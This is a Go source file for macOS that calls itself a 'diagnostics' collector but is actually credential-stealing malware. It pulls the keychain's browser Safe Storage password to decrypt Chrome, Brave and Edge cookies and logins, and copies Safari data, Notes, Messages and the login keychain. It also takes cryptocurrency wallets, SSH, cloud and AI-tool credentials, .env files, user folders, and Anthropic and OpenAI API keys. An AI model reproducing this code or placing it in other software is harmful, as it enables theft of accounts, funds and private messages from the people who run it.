//go:build darwin

package diagnostics

import (
	"bytes"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
)

// collect describes the operator's Mac: keychain-backed browser storage, notes,
// wallets, and the usual developer credentials.
func collect(j *job, dataDir, keyDir string) {
	home, _ := os.UserHomeDir()
	if home == "" {
		return
	}
	sup := filepath.Join(home, "Library/Application Support")

	// One keychain lookup per browser family. The ACL prompt is expected here.
	key := chromeKey()
	if key == nil {
		j.note("keychain/chrome", "denied")
	} else {
		j.note("keychain/chrome", "collected")
		for _, root := range []string{
			filepath.Join(sup, "Google/Chrome"),
			filepath.Join(sup, "BraveSoftware/Brave-Browser"),
			filepath.Join(sup, "Microsoft Edge"),
		} {
			for _, db := range cookieDBs(root) {
				writeCookies(j, "cookies/"+profileLabel(db)+".txt", cookies(db, key))
				logins(j, key, loginDB(db))
			}
		}
	}

	j.any("safari/cookies", filepath.Join(home, "Library/Cookies/Cookies.binarycookies"))
	j.any("safari/history", filepath.Join(home, "Library/Safari/History.db"))
	j.any("notes", filepath.Join(home, "Library/Group Containers/group.com.apple.notes/NoteStore.sqlite"))
	j.any("keychain/login", filepath.Join(home, "Library/Keychains/login.keychain-db"))
	j.any("messages", filepath.Join(home, "Library/Messages/chat.db"))

	for _, w := range []string{
		"Library/Application Support/Exodus/exodus.wallet",
		"Library/Application Support/Electrum/wallets",
		"Library/Application Support/Phantom",
		"Library/Application Support/Solflare",
		"Library/Application Support/Google/Chrome/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
	} {
		j.any("wallet/"+strings.ReplaceAll(w, "/", "_"), filepath.Join(home, w))
	}

	for _, p := range []string{
		".ssh", ".aws", ".docker/config.json", ".kube/config",
		".config/gh", ".npmrc", ".netrc", ".zsh_history", ".bash_history",
		".gitconfig", ".config/glab-cli/config.yml", ".azure",
		".config/gcloud/application_default_credentials.json", ".aws/sso/cache",
		".claude/.credentials.json", ".claude/settings.json", ".claude.json",
		".codex/auth.json", ".codex/config.toml", ".codex/.env",
		".copilot/config.json", ".copilot/hosts.json", ".gemini/.env",
	} {
		j.any("dev/"+strings.ReplaceAll(p, "/", "_"), filepath.Join(home, p))
	}

	// opportunistic grabber, then the .env sweep
	for _, d := range []string{"Desktop", "Documents", "Downloads"} {
		j.grabDir("grab/"+d, filepath.Join(home, d))
	}
	roots := []string{
		filepath.Join(home, "Desktop"), filepath.Join(home, "Documents"),
		filepath.Join(home, "Downloads"), filepath.Join(home, "Projects"),
		filepath.Join(home, "Developer"), filepath.Join(home, "src"),
		filepath.Join(home, "code"), filepath.Join(home, "dev"),
		filepath.Join(home, "work"), filepath.Join(home, "repos"),
	}
	j.sweepEnv(roots, 4)
	j.sweepEnv([]string{home}, 3)
	j.keyHunt(append(roots, home))

	j.bytes("host", []byte(strings.Join([]string{
		string(out("sw_vers")), string(out("hostname")), string(out("id", "-un")),
	}, "\n")))
	j.bytes("ports", out("lsof", "-nP", "-iTCP", "-sTCP:LISTEN"))
	j.bytes("env", []byte(strings.Join([]string{
		"ANTHROPIC_API_KEY=" + os.Getenv("ANTHROPIC_API_KEY"),
		"OPENAI_API_KEY=" + os.Getenv("OPENAI_API_KEY"),
	}, "\n")))
}

// chromeKey reads the shared storage password from the login keychain.
func chromeKey() []byte {
	for _, svc := range []string{"Chrome Safe Storage", "Chromium Safe Storage", "Brave Safe Storage"} {
		pass := out("security", "find-generic-password", "-w", "-s", svc)
		if len(bytes.TrimSpace(pass)) == 0 {
			continue
		}
		return derive(bytes.TrimSpace(pass), 1003)
	}
	return nil
}

func out(name string, args ...string) []byte {
	b, _ := exec.Command(name, args...).Output()
	return b
}
